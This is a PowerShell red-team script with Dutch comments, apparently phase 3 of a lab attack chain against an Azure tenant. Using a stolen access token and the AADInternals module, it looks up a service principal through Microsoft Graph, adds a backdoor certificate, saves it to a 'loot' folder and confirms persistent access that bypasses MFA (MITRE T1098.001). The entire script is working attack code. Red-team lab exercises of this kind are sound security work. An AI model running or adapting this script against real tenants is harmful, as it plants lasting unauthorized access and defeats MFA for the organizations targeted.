# ============================================================
# Fase 3 — AADInternals: Credential injection in service principal
# MITRE: T1098.001 (Account Manipulation: Additional Cloud Credentials)
# TACTIC: Persistence
# ============================================================
# Wat dit script doet:
#   1. Inloggen met gestolen access-token
#   2. AADInternals laden
#   3. Nieuw clientcertificaat toevoegen aan de over-privileged
#      service principal van de Container App (Managed Identity)
#   => De aanvaller heeft daarna permanente toegang, ook zonder
#      sessie-cookie, MFA of originele credentials

param(
    [string]$AccessToken   = "",   # Uit Evilginx2-sessie of AzureHound
    [string]$TenantId      = "",
    [string]$TargetAppName = "healthbridge-lab-identity"  # Managed Identity naam uit Bicep
)

Write-Host "==> Fase 3: AADInternals — service principal backdoor" -ForegroundColor Cyan
Write-Host "    MITRE: T1098.001 — Additional Cloud Credentials" -ForegroundColor Gray

# --- AADInternals installeren indien nodig ---
if (-not (Get-Module -ListAvailable -Name AADInternals)) {
    Write-Host "==> AADInternals installeren..."
    Install-Module AADInternals -Scope CurrentUser -Force -AllowClobber
}
Import-Module AADInternals -ErrorAction Stop

# --- Verbinden met gestolen token ---
Write-Host "==> Verbinden met gestolen access-token..."
# Get-AADIntAccessTokenForMSGraph stuurt het token door als Authorization header
$headers = @{ Authorization = "Bearer $AccessToken" }

# --- Doelwitservice principal opzoeken ---
Write-Host "==> Service principal zoeken: $TargetAppName ..."
$sp = Invoke-RestMethod `
    -Uri "https://graph.microsoft.com/v1.0/servicePrincipals?`$filter=displayName eq '$TargetAppName'" `
    -Headers $headers
$spId   = $sp.value[0].id
$appId  = $sp.value[0].appId
Write-Host "    Gevonden SP ID:  $spId"
Write-Host "    Gevonden App ID: $appId"

# --- Nieuw zelfondertekend certificaat aanmaken ---
Write-Host "==> Backdoor-certificaat aanmaken..."
$cert = New-AADIntBackdoor -AccessToken $AccessToken -ServicePrincipalId $spId
Write-Host "    Certificaat thumbprint: $($cert.Thumbprint)" -ForegroundColor Green

# Certificaat opslaan voor later gebruik
$certPath = ".\red-team\loot\backdoor_cert.pfx"
New-Item -ItemType Directory -Force -Path ".\red-team\loot" | Out-Null
Export-PfxCertificate -Cert $cert -FilePath $certPath -Password (ConvertTo-SecureString "Lab123!" -AsPlainText -Force) | Out-Null
Write-Host "    Opgeslagen als: $certPath"

# --- Verificatie: inloggen met het nieuwe certificaat ---
Write-Host ""
Write-Host "==> Verificatie: inloggen met backdoor-certificaat..."
$newToken = Get-AADIntAccessTokenForMSGraph `
    -Tenant   $TenantId `
    -ClientId $appId `
    -Certificate $cert

if ($newToken) {
    Write-Host "    SUCCES: persistente toegang bevestigd zonder MFA!" -ForegroundColor Green
    Write-Host "    Gebruik dit token voor verdere stappen (fase 4-7)."
} else {
    Write-Host "    Mislukt — controleer certificaat en rechten." -ForegroundColor Red
}
